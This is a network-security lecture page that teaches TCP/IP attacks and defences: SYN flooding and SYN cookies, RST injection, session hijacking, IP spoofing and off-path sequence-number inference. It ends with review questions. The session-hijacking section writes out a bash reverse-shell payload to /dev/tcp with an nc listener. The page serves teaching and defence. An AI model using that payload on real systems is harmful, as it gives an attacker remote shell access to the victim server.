---
layout: default
title: "L6 · TCP/IP Attacks"
parent: TCP/IP Security
nav_order: 4
---

# L6 · TCP/IP Attacks
{: .no_toc }

Port scanning and knocking, SYN flooding and SYN cookies, RST and session-hijacking attacks, blind vs non-blind IP spoofing, ISN predictability, and the off-path sequence-number inference attack.
{: .fs-5 .fw-300 }

<details markdown="block">
  <summary>Table of contents</summary>
  {: .text-delta }
1. TOC
{:toc}
</details>

{: .objectives }
> - Explain port scanning and port knocking (and why knocking is weak against replay).
> - Explain SYN flooding, why spoofed random source IPs work, and how **SYN cookies** defeat it.
> - List the fields a spoofed RST or injected segment needs, and explain why SSH does not stop RST attacks.
> - Explain session hijacking and a reverse shell.
> - Compare non-blind and blind spoofing; explain why ISNs must be unpredictable.
> - Explain how the **TCP sequence-number inference** attack works and the defences.

---

## Reconnaissance

- **Port scanning:** try TCP (or UDP) connections to every port to see which services run. Usually the first step of an attack.
- **Port knocking:** connect to closed ports in a secret order to open a port.
  - Brute force is hard: $$65536^k$$ sequences for $$k$$ knocks.
  - **Replay** is easy: an eavesdropper records and repeats the knocks. Defence: a **time-dependent** knock sequence.

## SYN flooding

**Idea:** fill the server's **half-open (SYN) queue** so no new TCB fits and new connections are refused.

**How:** send many SYNs and never send the final ACK.

- Use **random spoofed source IPs**, otherwise a firewall simply blocks the one source.
- The server's SYN-ACKs go to the spoofed addresses. Most are unassigned and silently dropped, so TCBs stay queued. If a SYN-ACK reaches a real host, it replies **RST** and that TCB is removed, but this is the rare case.
- Effect (seen with `netstat`): many `SYN_RECV` entries from random IPs on port 23; `top` shows low CPU. The server is alive but **cannot accept new connections on that port**.

### Countermeasure: SYN cookies

The server **stores nothing** for half-open connections. Instead it encodes the state in its ISN:

{% include fig.html src="l06-syn-cookie.svg" caption="5-bit timestamp, 3-bit encoded MSS, 24-bit MAC over the 4-tuple and timestamp with a server-only secret key." %}

```mermaid
sequenceDiagram
  participant C as Client
  participant S as Server
  C->>S: SYN, seq = x
  Note right of S: H = keyed hash of 4-tuple and time. Nothing stored.
  S->>C: SYN-ACK, seq = H, ack = x+1
  C->>S: ACK, ack = H+1
  Note right of S: recompute H, check ack-1 = H, then create TCB
```
<p class="figcap">A spoofing attacker never receives H, so cannot complete the handshake; a genuine client returns H+1.</p>

## TCP reset attack

Goal: break an existing connection with a forged **RST**. The spoofed packet needs:

| Field | Value |
|:--|:--|
| Source IP, source port | The other endpoint |
| Destination IP, destination port | The victim endpoint |
| **Sequence number** | **Within the receiver's window** |

An attacker **on the same LAN or on the path** sniffs these (e.g. Wireshark on a telnet session: port 23, client port, next seq). Works on long-lived video streams too (seq numbers move fast, so tools like Netwox 78 reset every packet), though continuous RSTs look suspicious.

{: .key }
> **Does SSH stop RST attacks? No.** SSH encrypts **above** the transport layer, so the TCP header stays in the clear and only the header is needed for a RST. Encryption at the **network layer** (IPsec) protects the whole TCP header and would stop sniffing/spoofing of it.

## Session hijacking (TCP injection)

Same fields as RST (4-tuple + sequence number in window), but the packet carries **data** that the server treats as coming from the client, e.g. a command in a telnet session.

- If the receiver has data up to $$x$$, the next expected is $$x+1$$. A packet at $$x+\delta$$ is buffered out of order (no effect until the gap is filled); if $$\delta$$ is too large it falls outside the window and is dropped.
- Best payload: a **reverse shell**:

```
/bin/bash -i > /dev/tcp/10.0.2.70/9090 0<&1 2>&1
```

| Part | Meaning |
|:--|:--|
| `-i` | Interactive shell |
| `> /dev/tcp/10.0.2.70/9090` | stdout → TCP connection to the attacker's listener |
| `0<&1` | stdin from the same connection |
| `2>&1` | stderr to the same connection |

The server now runs a shell whose input and output belong to the attacker (who listens with `nc -lv 9090`).

## IP spoofing under TCP

Meaningful spoofing over TCP is harder than editing the IP header: the attacker must also produce valid sequence/ack numbers.

| | **Non-blind** | **Blind** |
|:--|:--|:--|
| Attacker position | Same subnet / on path | Anywhere (off-path) |
| How seq numbers are learned | **Sniff** them | Must **guess / infer** them |

### Non-blind spoofing with r-utilities

Attacker B impersonates trusted A to server S. Problem: S's SYN-ACK goes to the real A, which answers **RST** and kills the connection. Fix: **DoS A first** (e.g. SYN-flood it) so it drops S's replies. Being on the same collision domain, B still sees S's replies in promiscuous mode. *A DoS attack is used to enable another attack.*

### Blind spoofing and ISN predictability

```
A → B : SYN(ISN_A)
B → A : SYN(ISN_B), ACK(ISN_A + 1)      ← the off-path attacker can't see this
M(A) → B : ACK(ISN_B + 1)               ← so must guess ISN_B
```

The ISN is the **only randomness** in the handshake, so it must be unpredictable. All of these are bad, because the attacker can predict the next ISN: always 0; ISN++ per connection; hash of own IP; PRG seeded with the destination IP.

## TCP sequence-number inference (Qian et al.)

Even with random 32-bit ISNs, an **off-path** attacker with help from **unprivileged malware** on the victim's phone can hijack connections.

**Needs:**
1. The **4-tuple**: malware reads it with `netstat -nn` (no root).
2. **Feedback** on whether a guessed seq number is in the window.

**Side channel (Linux 3.2.6):** when an out-of-window packet arrives, `tcp_send_dupack()` updates a **global counter** `DelayedACKLost`, incremented if the guessed seq is below the expected value $$Y$$, unchanged otherwise. Any app can read the counter → yes/no answer per probe.

**Binary search:** each probe halves the 2³² space, so ≤ **32 probes** find $$Y$$.

{% include fig.html src="l06-binary-search.svg" caption="Each probe halves the candidate space: 32 probes for a 32-bit sequence number." %}

### Client-side injection

```mermaid
sequenceDiagram
  participant App as Victim app
  participant Mal as Malware (unprivileged)
  participant Att as Off-path attacker
  participant Srv as Legit server (Facebook)
  App->>Srv: TCP handshake + HTTP request
  Mal->>Att: 4-tuple from netstat
  Att->>App: probes with guessed seq numbers
  Mal->>Att: counter feedback (in or out of window)
  Att->>App: fake HTTP response with malicious JavaScript
  Srv->>App: real response arrives later and is ignored
```
<p class="figcap">The attacker must win the race; Facebook took over 1 s (up to ~1.5 s) to answer mobiles, enough time to infer and inject.</p>

{: .key }
> Root cause: OSes keep too much **shared state**, and harmless-looking aggregate statistics leak per-connection secrets.
> **Defences:** always use **SSL/TLS**; remove unnecessary state; isolate state so the side channel disappears.

## Preventing sniffing

- **Encrypt** (SSH, TLS): captured packets are useless.
- In switched networks, detect (IDS) or prevent (switch MAC filtering) **ARP spoofing**.
- Keep attackers out: a sniffer must be on your segment and needs root to start.

---

## Flashcards

{% include flashcards.html decks="l06" %}

## Check yourself

<details markdown="block">
<summary>1. Why does a SYN flood use random spoofed source IPs, and why don't the servers' SYN-ACKs undo the attack?</summary>

A single source IP could be blocked by a firewall. SYN-ACKs to unassigned addresses are dropped silently, so the TCBs stay in the queue until timeout; only the few that reach live hosts trigger RSTs that free a slot.
</details>

<details markdown="block">
<summary>2. How does a SYN cookie let the server avoid storing state, and why can't a spoofer pass the check?</summary>

The ISN is a keyed MAC of the 4-tuple and a timestamp. When the ACK arrives, the server recomputes it and checks ack − 1. The spoofer never receives the SYN-ACK (it went to the spoofed address) and cannot compute the MAC without the server's key.
</details>

<details markdown="block">
<summary>3. Which fields must a spoofed RST carry? Would IPsec stop the attack?</summary>

Source/destination IP, source/destination port, and a sequence number within the receiver's window. Yes: IPsec authenticates (and can encrypt) the TCP header, so forged segments fail the integrity check and the headers can't be sniffed.
</details>

<details markdown="block">
<summary>4. In non-blind r-utility spoofing, why must the attacker DoS the trusted host?</summary>

The server sends its SYN-ACK to the real trusted host, which never started a connection and would answer RST, tearing it down. DoSing it stops those RSTs.
</details>

<details markdown="block">
<summary>5. What two things does the off-path inference attacker need, and where does each come from?</summary>

The 4-tuple (from netstat, readable by unprivileged malware) and in/out-of-window feedback (the global DelayedACKLost counter, also readable by malware). Binary search then finds the sequence number in ≤ 32 probes.
</details>

<details markdown="block">
<summary>6. With 4 knocks, how many port-knock sequences are there? Why is that not enough?</summary>

$$65536^4 = 2^{64}$$. Brute force is infeasible, but anyone who observes one knock sequence can replay it unless the sequence changes with time.
</details>
